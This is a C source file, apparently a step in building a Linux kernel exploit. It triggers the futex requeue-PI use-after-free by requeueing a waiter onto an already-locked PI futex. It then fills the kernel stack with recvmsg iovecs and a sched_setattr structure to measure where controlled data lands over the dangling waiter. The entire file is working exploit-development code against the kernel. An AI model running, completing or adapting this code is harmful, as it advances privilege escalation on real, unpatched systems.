/* uaf8_test.c — 测量 recvmsg 的 iovstack 与 sched_setattr 的 attr 相对 W 的栈偏移 */
#define _GNU_SOURCE
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <stdint.h>
#include <pthread.h>
#include <sched.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/uio.h>
#include <sys/socket.h>
#include <linux/futex.h>
#include <time.h>

static volatile uint32_t *f_target,*f_wait,*f_chain;
static volatile int waiter_ready, owner_started, waiter_waiting, phase;
static int sv[2];

static long fop(volatile uint32_t *u,int op,uint32_t val,void*to,void*u2,uint32_t v3){
  return syscall(SYS_futex,u,op,val,to,u2,v3);
}

struct sched_attr_k { uint32_t size, sched_policy; uint64_t sched_flags; int32_t sched_nice; uint32_t sched_priority; uint64_t sched_runtime, sched_deadline, sched_period; };

static void *waiter_thread(void *x){
  (void)x;
  fop(f_chain,FUTEX_LOCK_PI,0,NULL,NULL,0);
  waiter_ready=1;
  while(!owner_started) usleep(1000);
  struct timespec ts; clock_gettime(CLOCK_MONOTONIC,&ts); ts.tv_sec+=1;
  waiter_waiting=1;
  long w=fop(f_wait,FUTEX_WAIT_REQUEUE_PI,0,&ts,(void*)f_target,0);
  printf("waiter wait ret=%ld errno=%d tid=%d\n",w,errno,gettid());
  while(phase<1) usleep(1000);
  struct iovec iov[8]; char buf[64]; memset(buf,'B',sizeof buf);
  for(int i=0;i<8;i++){ iov[i].iov_base=buf; iov[i].iov_len=8; }
  struct msghdr msg; memset(&msg,0,sizeof msg);
  msg.msg_iov=iov; msg.msg_iovlen=8;
  ssize_t n=recvmsg(sv[0],&msg,MSG_DONTWAIT);
  printf("waiter recvmsg n=%zd errno=%d\n",n,errno);
  while(phase<2) usleep(1000);
  struct sched_attr_k at; memset(&at,0,sizeof at); at.size=sizeof at; at.sched_policy=SCHED_BATCH;
  long sr=syscall(SYS_sched_setattr,0,&at,0);
  printf("waiter sched_setattr ret=%ld errno=%d\n",sr,errno);
  return NULL;
}

static void *owner_thread(void *x){
  (void)x;
  fop(f_target,FUTEX_LOCK_PI,0,NULL,NULL,0);
  while(!waiter_ready) usleep(1000);
  owner_started=1;
  long lch=fop(f_chain,FUTEX_LOCK_PI,0,NULL,NULL,0);
  printf("owner lock chain ret=%ld\n",lch);
  return NULL;
}

int main(void){
  if(socketpair(AF_UNIX,SOCK_DGRAM,0,sv)) return 1;
  f_target=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_wait  =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_chain =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  *f_target=0;*f_wait=0;*f_chain=0;
  pthread_t tw,to;
  pthread_create(&tw,NULL,waiter_thread,NULL);
  pthread_create(&to,NULL,owner_thread,NULL);
  while(!waiter_waiting||!owner_started) usleep(1000);
  usleep(100000);
  long r=fop(f_wait,FUTEX_CMP_REQUEUE_PI,1,(void*)1,(void*)f_target,0);
  printf("REQUEUE ret=%ld errno=%d\n",r,errno);
  sleep(2); phase=1; sleep(1); phase=2; sleep(1);
  printf("done\n");
  return 0;
}
